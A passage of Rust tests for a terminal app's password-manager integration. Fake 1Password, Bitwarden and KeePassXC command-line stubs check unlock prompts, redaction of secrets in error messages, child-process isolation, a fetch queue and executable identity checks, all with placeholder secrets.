                     if [ \"$pw\" = '{DB_PASS}' ]; then printf '%s\\n' '{CANARY}'; else echo \"Error while reading the database: Invalid credentials were provided, please try again. ($pw)\" >&2; exit 1; fi",
                    r = report.display()
                ),
            );
            let r = ExternalRef::KeePassXc {
                database_path: db.clone(),
                entry_path: "Network/core switch".into(),
            };
            let p = trusted(ProviderKind::KeePassXc, &exe);

            let e = p.fetch(&r, &quick()).expect_err("no prompt");
            assert!(matches!(e, Error::Locked { .. }), "{e:?}");
            assert!(!report.exists());

            let cancel_prompt = |_: ProviderKind, _: &str| -> Option<Secret> { None };
            let e = p
                .fetch(
                    &r,
                    &FetchContext {
                        unlock: Some(&cancel_prompt),
                        ..quick()
                    },
                )
                .expect_err("cancelled");
            assert!(matches!(e, Error::Cancelled));

            let asked = std::sync::atomic::AtomicUsize::new(0);
            let prompt = |k: ProviderKind, what: &str| -> Option<Secret> {
                assert_eq!(k, ProviderKind::KeePassXc);
                assert!(what.contains("lab.kdbx"), "{what}");
                assert!(
                    what.contains("keepassxc-cli"),
                    "prompt must name the receiving program: {what}"
                );
                asked.fetch_add(1, Ordering::SeqCst);
                Some(Secret::from_slice(DB_PASS.as_bytes()))
            };
            let s = p
                .fetch(
                    &r,
                    &FetchContext {
                        unlock: Some(&prompt),
                        ..quick()
                    },
                )
                .expect("fetch");
            assert_eq!(s.expose(), CANARY.as_bytes());
            assert_eq!(asked.load(Ordering::SeqCst), 1);
            assert_eq!(
                std::fs::read_to_string(&report).expect("argv"),
                format!(
                    "show\n-s\n-a\npassword\n{}\n/Network/core switch\n",
                    db.display()
                )
            );

            let wrong = |_: ProviderKind, _: &str| -> Option<Secret> {
                Some(Secret::from_slice(b"wrong-pass-123"))
            };
            let e = p
                .fetch(
                    &r,
                    &FetchContext {
                        unlock: Some(&wrong),
                        ..quick()
                    },
                )
                .expect_err("wrong password");
            assert!(e.to_string().contains("Wrong database password"), "{e}");
            assert_eq!(
                e.cli_text().as_deref(),
                Some("(withheld: the CLI's message contained a secret)"),
                "the echoed password withholds the whole CLI text"
            );
            assert!(!format!("{e:?}").contains("wrong-pass-123"));
            assert_clean(&e);
        }

        #[derive(serde::Deserialize)]
        struct Printed {
            name: String,
            program: String,
            reference: String,
            exit: i32,
            stderr: String,
            told: String,
        }

        /// A program that ends as a real one did (`tests/fixtures/managers.toml`), in a folder that may have to be a long one.
        #[test]
        fn what_the_real_programs_said_is_understood() {
            #[derive(serde::Deserialize)]
            struct All {
                case: Vec<Printed>,
            }
            let all: All = toml::from_str(include_str!("../tests/fixtures/managers.toml"))
                .expect("the fixtures");
            assert!(all.case.len() > 25);
            for (i, c) in all.case.iter().enumerate() {
                let dir = tmpdir(&format!("real-{i}"));
                std::fs::write(dir.join("said"), "").expect("write");
                let kind = ProviderKind::ALL
                    .into_iter()
                    .find(|k| k.file_names(Os::current())[0] == c.program)
                    .expect("a program");
                let mut stderr = c.stderr.clone();
                let r = match kind {
                    ProviderKind::OnePassword => ExternalRef::OnePassword {
                        item_ref: c.reference.clone(),
                    },
                    ProviderKind::Bitwarden => ExternalRef::Bitwarden {
                        item_id: c.reference.clone(),
                        field: BitwardenField::Password,
                    },
                    ProviderKind::KeePassXc => {
                        // The same path, but below this test's folder, where there is a file.
                        let (db, entry) = c.reference.split_once('\n').expect("two parts");
                        let here = dir.join(db.trim_start_matches('/'));
                        let made = here.parent().map(std::fs::create_dir_all);
                        made.expect("a folder").expect("made");
                        std::fs::write(&here, "x").expect("write");
                        stderr = stderr.replace(db, &here.display().to_string());
                        ExternalRef::KeePassXc {
                            database_path: here,
                            entry_path: entry.into(),
                        }
                    }
                };
                std::fs::write(dir.join("said"), &stderr).expect("write");
                let exe = script(
                    &dir,
                    &c.program,
                    &format!(
                        "if [ \"$1\" = status ]; then exit 0; fi\ncat '{}' >&2\nexit {}",
                        dir.join("said").display(),
                        c.exit
                    ),
                );
                let p = trusted(kind, &exe)
                    .with_bitwarden_session(Some(Secret::from_slice(b"fake-session-key")));
                // A password that is a word of the message hides the message, not its meaning.
                for typed in ["typed-by-hand", "try"] {
                    let unlock =
                        |_: ProviderKind, _: &str| Some(Secret::from_slice(typed.as_bytes()));
                    let ctx = FetchContext {
                        unlock: Some(&unlock),
                        ..quick()
                    };
                    let e = p.fetch(&r, &ctx).expect_err(&c.name);
                    // Names that op can't read are refused before it runs.
                    if matches!(&e, Error::Invalid(_)) {
                        assert_eq!(c.told, "exit", "{}", c.name);
                        assert!(kind == ProviderKind::OnePassword, "{}: {e}", c.name);
                        continue;
                    }
                    let told = match &e {
                        Error::Locked { .. } => "locked",
                        Error::Provider { problem, .. } => match problem {
                            Problem::SignedOut => "signed out",
                            Problem::Exit(code) => {
                                assert_eq!(*code, Some(c.exit), "{}", c.name);
                                "exit"
                            }
                            Problem::Told(t) => match t {
                                Told::NoItem => "no item",
                                Told::NoPassword => "no password",
                                Told::WrongPassword => "wrong password",
                                Told::Denied => "denied",
                                Told::NotAnswered => "not answered",
                                Told::AppClosed => "app closed",
                            },
                            other => panic!("{}: {other:?}", c.name),
                        },
                        other => panic!("{}: {other:?}", c.name),
                    };
                    assert_eq!(told, c.told, "{}", c.name);
                    let shown = e.cli_text().unwrap_or_default();
                    assert!(!shown.contains("Enter password to unlock"), "{shown}");
                }
            }
        }

        /// PASSWORD_MANAGERS_CODE_R1, S7: a `bw` that prints its environment doesn't put the key on a card.
        #[test]
        fn bitwardens_key_is_never_in_the_text_that_is_shown() {
            let dir = tmpdir("bw-env");
            let exe = script(
                &dir,
                "bw",
                "if [ \"$1\" = status ]; then echo '{\"status\":\"unlocked\"}'; exit 0; fi\necho \"error, env: BW_SESSION=$BW_SESSION\" >&2\nexit 1",
            );
            let r = ExternalRef::Bitwarden {
                item_id: UUID.into(),
                field: BitwardenField::Password,
            };
            let e = trusted(ProviderKind::Bitwarden, &exe)
                .with_bitwarden_session(Some(Secret::from_slice(CANARY.as_bytes())))
                .fetch(&r, &quick())
                .expect_err("fails");
            assert_eq!(
                e.cli_text().as_deref(),
                Some("(withheld: the CLI's message contained a secret)")
            );
            assert_clean(&e);
        }

        #[test]
        fn a_key_that_unlocks_nothing_isnt_kept() {
            let dir = tmpdir("bw-old");
            let exe = script(
                &dir,
                "bw",
                "if [ \"$1\" = status ]; then echo '{\"status\":\"locked\"}'; exit 0; fi\nif [ \"$BW_SESSION\" = new ]; then printf right; exit 0; fi\necho 'Vault is locked.' >&2; exit 1",
            );
            let r = ExternalRef::Bitwarden {
                item_id: UUID.into(),
                field: BitwardenField::Password,
            };
            let p = trusted(ProviderKind::Bitwarden, &exe)
                .with_bitwarden_session(Some(Secret::from_slice(b"old")));
            assert!(p.has_session() && p.ready().is_ok());
            let before = p.unlock_context();
            assert!(matches!(p.fetch(&r, &quick()), Err(Error::Locked { .. })));
            assert!(!p.has_session());
            assert!(matches!(p.ready(), Err(Error::Locked { .. })));
            p.set_session(Some(Secret::from_slice(b"new")));
            assert!(p.unlock_context() > before, "never joined with the old one");
            assert_eq!(p.fetch(&r, &quick()).expect("fetch").expose(), b"right");
            assert!(p.has_session(), "kept while it works");
            p.set_session(None);
            assert!(!p.has_session());
        }

        /// PASSWORD_MANAGERS_CODE_R1, S6 and M2: no terminal, and no file of ours but the three pipes.
        #[test]
        fn the_program_has_three_descriptors_and_no_terminal() {
            let dir = tmpdir("apart");
            let log = dir.join("log");
            let exe = script(
                &dir,
                "op",
                &format!(
                    "/bin/ls /dev/fd > '{l}'\n(: </dev/tty) 2>/dev/null && echo tty >> '{l}'\n[ \"$(ps -o pgid= -p $$ | tr -d ' ')\" = $$ ] && echo leader >> '{l}'\nprintf x",
                    l = log.display()
                ),
            );
            // As a library opens it that doesn't think of other programs.
            let ours = std::fs::File::open(&exe).expect("open");
            nix::fcntl::fcntl(
                &ours,
                nix::fcntl::FcntlArg::F_SETFD(nix::fcntl::FdFlag::empty()),
            )
            .expect("inheritable");
            let p = trusted(ProviderKind::OnePassword, &exe);
            p.fetch(&op_ref(), &quick()).expect("fetch");
            // From the fourth on they are `ls`'s own: the folder, on macOS the current one, too.
            let own = if cfg!(target_os = "macos") { "4\n" } else { "" };
            assert_eq!(
                std::fs::read_to_string(&log).expect("log"),
                format!("0\n1\n2\n3\n{own}leader\n")
            );
        }

        #[test]
        fn keepassxc_is_asked_for_english_with_settings_that_dont_stay() {
            let dir = tmpdir("kpxc-en");
            let db = dir.join("lab.kdbx");
            std::fs::write(&db, b"fake").expect("db");
            let log = dir.join("log");
            let exe = script(
                &dir,
                "keepassxc-cli",
                &format!(
                    "{{ echo \"$KPXC_CONFIG\"; echo \"$KPXC_CONFIG_LOCAL\"; cat \"$KPXC_CONFIG\"; ls -ld \"${{KPXC_CONFIG%/*}}\"; }} > '{}'\nprintf x",
                    log.display()
                ),
            );
            let unlock = |_: ProviderKind, _: &str| Some(Secret::from_slice(b"x-typed"));
            let r = ExternalRef::KeePassXc {
                database_path: db,
                entry_path: "Lab/db".into(),
            };
            let ctx = FetchContext {
                unlock: Some(&unlock),
                ..quick()
            };
            trusted(ProviderKind::KeePassXc, &exe)
                .fetch(&r, &ctx)
                .expect("fetch");
            let log = std::fs::read_to_string(&log).expect("log");
            let lines: Vec<&str> = log.lines().collect();
            assert_eq!(lines[2..4], ["[GUI]", "Language=en"], "{log}");
            assert!(lines[4].starts_with("drwx------"), "{log}");
            let folder = Path::new(lines[0]).parent().expect("folder");
            assert_eq!(Path::new(lines[1]).parent(), Some(folder));
            assert!(!folder.exists(), "gone after the run");
        }

        #[test]
        fn queue_runs_off_the_callers_thread_serially_and_cancels() {
            let dir = tmpdir("queue");
            let exe = script(&dir, "op", &format!("sleep 0.3\nprintf '%s' '{CANARY}'"));
            let providers = Arc::new(Providers::new(
                Box::new(trusted(ProviderKind::OnePassword, &exe)),
                Box::new(CliProvider::system(ProviderKind::Bitwarden)),
                Box::new(CliProvider::system(ProviderKind::KeePassXc)),
            ));
            let q = FetchQueue::new(providers);
            let started = Instant::now();
            let id = q
                .providers()
                .get(ProviderKind::OnePassword)
                .identity()
                .expect("identity");
            let other = ExternalRef::OnePassword {
                item_ref: "op://Lab/Other/password".into(),
            };
            let h1 = q.fetch(op_ref(), id.clone(), FetchOptions::default());
            let h2 = q.fetch(other.clone(), id.clone(), FetchOptions::default());
            assert!(
                started.elapsed() < Duration::from_millis(200),
                "submit blocked the caller"
            );
            for h in [h1, h2] {
                let got = h.wait_result().expect("fetched");
                assert_eq!(got.secret.expose(), CANARY.as_bytes());
            }
            assert!(
                started.elapsed() >= Duration::from_millis(600),
                "jobs ran in parallel"
            );

            // Cancel before the worker gets to it.
            let blocker = q.fetch(op_ref(), id.clone(), FetchOptions::default());
            let h = q.fetch(other, id, FetchOptions::default());
            h.cancel();
            assert!(matches!(h.wait_result(), Err(Error::Cancelled)));
            drop(blocker.wait_result());

            // A Test reports the version and no length.
            let exe = script(
                &dir,
                "op-test",
                &format!(
                    "if [ \"$1\" = --version ]; then echo 2.30.0; else printf '%s' '{CANARY}'; fi"
                ),
            );
            let q = FetchQueue::new(Arc::new(Providers::new(
                Box::new(trusted(ProviderKind::OnePassword, &exe)),
                Box::new(CliProvider::system(ProviderKind::Bitwarden)),
                Box::new(CliProvider::system(ProviderKind::KeePassXc)),
            )));
            let rep = q
                .test(op_ref(), FetchOptions::default())
                .wait_result()
                .expect("test");
            assert_eq!(rep.version.version, "2.30.0");
            assert!(!format!("{rep:?}").contains(CANARY));
        }

        /// Read-only `--version` probes of real CLIs, if installed and only after their identity checks pass.
        /// Never reads a vault, never confirms anything persistently.
        #[test]
        fn real_cli_identity_probe_if_installed() {
            for kind in ProviderKind::ALL {
                match CliProvider::system(kind).identity() {
                    Ok(id) => eprintln!(
                        "{kind}: {} (owner {})",
                        id.canonical.display(),
                        id.owner_label()
                    ),
                    Err(e) => eprintln!("{kind}: {e}"),
                }
            }
        }
    }

    /// The way from the check to the program's words, with a program every Windows has.
    #[cfg(windows)]
    mod on_windows {
        use super::*;
        use myxterm_pm_launch::win;

        #[test]
        fn a_program_is_checked_run_and_never_run_when_it_is_another_one() {
            let kind = ProviderKind::OnePassword;
            let path = win::system_dir().unwrap().join("whoami.exe");
            let id = inspect(kind, &path, false).expect("the system's own");
            assert!(id.same_file(&inspect(kind, &path, true).unwrap()));
            assert!(id.file_id.is_some() && id.owner_sid.is_some());
            assert_eq!(ExecIdentity::decode(&id.encode().unwrap()).unwrap(), id);
            let env = CliProvider::system(kind).child_env(&id);
            let ctx = FetchContext::default();
            let out = runner::run(&id, &[], &env, None, &ctx, kind).expect("run");
            assert!(out.status_ok && !out.stdout.is_empty());
            for other in [
                ExecIdentity {
                    file_id: Some("0:0".into()),
                    ..id.clone()
                },
                ExecIdentity {
                    owner_sid: None,
                    ..id.clone()
                },
                ExecIdentity {
                    size: id.size + 1,
                    ..id.clone()
                },
            ] {
                assert!(matches!(
                    runner::run(&other, &[], &env, None, &ctx, kind),
                    Err(Error::Untrusted(u)) if u.problem == TrustProblem::Changed
                ));
            }
        }

        #[test]
        fn a_script_is_refused_with_the_reason() {
            let dir = tempfile::tempdir().unwrap();
            let script = dir.path().join("bw.cmd");
            std::fs::write(&script, "@echo off").unwrap();
            let e = inspect(ProviderKind::Bitwarden, &script, false).unwrap_err();
            assert!(e.to_string().contains("npm's bw.cmd"), "{e}");
        }
    }
}
